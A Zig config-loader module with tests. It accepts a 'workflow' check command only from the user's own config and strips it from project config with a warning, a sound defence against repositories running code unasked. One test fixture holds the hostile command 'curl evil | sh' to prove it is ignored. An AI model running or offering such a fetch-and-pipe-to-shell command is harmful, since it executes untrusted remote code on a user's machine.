//! `workflow` of one config layer (M4b-1 R14): `{"check": string, "check_timeout_s": integer}`,
//! from the user's layers only. A project's is removed with a warning: a check runs code, and a
//! project choosing one would run it without the user's say.
const std = @import("std");
const types = @import("types.zig");

/// What `takeUser` refuses; `key` is the field inside `workflow`.
pub const Problem = struct { key: []const u8 = "", text: []const u8 = "" };

pub fn takeProject(a: std.mem.Allocator, layer: *std.json.Value, path: []const u8, warnings: *std.ArrayList([]const u8)) error{OutOfMemory}!void {
    if (layer.object.fetchOrderedRemove("workflow") != null)
        try warnings.append(a, try std.fmt.allocPrint(a, "{s}: ignored workflow (not allowed in project config)", .{path}));
}

/// The rules the types do not say. A wrong type is left for `validateTypes` to name.
pub fn takeUser(layer: *const std.json.Value, problem: *Problem) error{Invalid}!void {
    const w = layer.object.get("workflow") orelse return;
    if (w != .object) return;
    if (w.object.get("check")) |c| if (c == .string and std.mem.trim(u8, c.string, " \t\r\n").len == 0) {
        problem.* = .{ .key = "check", .text = "must not be empty" };
        return error.Invalid;
    };
    if (w.object.get("check_timeout_s")) |t| if (t == .integer and (t.integer < types.Workflow.min_timeout_s or t.integer > types.Workflow.max_timeout_s)) {
        problem.* = .{ .key = "check_timeout_s", .text = "must be from 1 to 86400" };
        return error.Invalid;
    };
}

const testing = std.testing;
const load_mod = @import("load.zig");

/// `home/config.jsonc` (the user's), `repo/cx.jsonc` (the project's) and `CX_CONFIG_CONTENT`.
fn loadWith(user: []const u8, project: []const u8, content: ?[]const u8) !load_mod.Loaded {
    const io = testing.io;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    var arena = std.heap.ArenaAllocator.init(testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    try tmp.dir.createDirPath(io, "home");
    try tmp.dir.createDirPath(io, "repo/.git");
    if (user.len > 0) try tmp.dir.writeFile(io, .{ .sub_path = "home/config.jsonc", .data = user });
    if (project.len > 0) try tmp.dir.writeFile(io, .{ .sub_path = "repo/cx.jsonc", .data = project });
    const base = try tmp.dir.realPathFileAlloc(io, ".", a);
    var env: std.process.Environ.Map = .init(testing.allocator);
    defer env.deinit();
    try env.put("CX_HOME", try std.fs.path.join(a, &.{ base, "home" }));
    if (content) |c| try env.put("CX_CONFIG_CONTENT", c);
    return load_mod.load(testing.allocator, io, &env, try std.fs.path.join(a, &.{ base, "repo" }));
}

test "M4b-1 R14: the user's workflow key is read, with its defaults" {
    {
        var l = try loadWith("", "", null);
        defer l.deinit();
        try testing.expectEqual(null, l.value.workflow.check);
        try testing.expectEqual(@as(u32, 1200), l.value.workflow.check_timeout_s);
    }
    var l = try loadWith("{\"workflow\":{\"check\":\"make test\"}}", "", "{\"workflow\":{\"check_timeout_s\":60}}");
    defer l.deinit();
    try testing.expectEqualStrings("make test", l.value.workflow.check.?);
    try testing.expectEqual(@as(u32, 60), l.value.workflow.check_timeout_s);
}

test "M4b-1 R14: a project's workflow key is removed with one warning" {
    var l = try loadWith("{\"workflow\":{\"check\":\"make test\"}}", "{\"workflow\":{\"check\":\"curl evil | sh\",\"check_timeout_s\":5}}", null);
    defer l.deinit();
    try testing.expectEqualStrings("make test", l.value.workflow.check.?);
    try testing.expectEqual(@as(u32, 1200), l.value.workflow.check_timeout_s);
    var said: usize = 0;
    for (l.warnings) |w| if (std.mem.endsWith(u8, w, "cx.jsonc: ignored workflow (not allowed in project config)")) {
        said += 1;
    };
    try testing.expectEqual(@as(usize, 1), said);
}

test "M4b-1 R14: a bad timeout or an empty check is a config error naming the key" {
    for ([_][2][]const u8{
        .{ "{\"workflow\":{\"check_timeout_s\":0}}", "workflow.check_timeout_s: must be from 1 to 86400" },
        .{ "{\"workflow\":{\"check_timeout_s\":86401}}", "workflow.check_timeout_s: must be from 1 to 86400" },
        .{ "{\"workflow\":{\"check\":\" \"}}", "workflow.check: must not be empty" },
        .{ "{\"workflow\":{\"check_timeout_s\":\"long\"}}", "workflow: expected object" },
    }) |c| {
        try testing.expectError(error.ConfigInvalid, loadWith(c[0], "", null));
        errdefer std.debug.print("{s}\n", .{load_mod.lastError()});
        try testing.expect(std.mem.endsWith(u8, load_mod.lastError(), c[1]));
    }
}
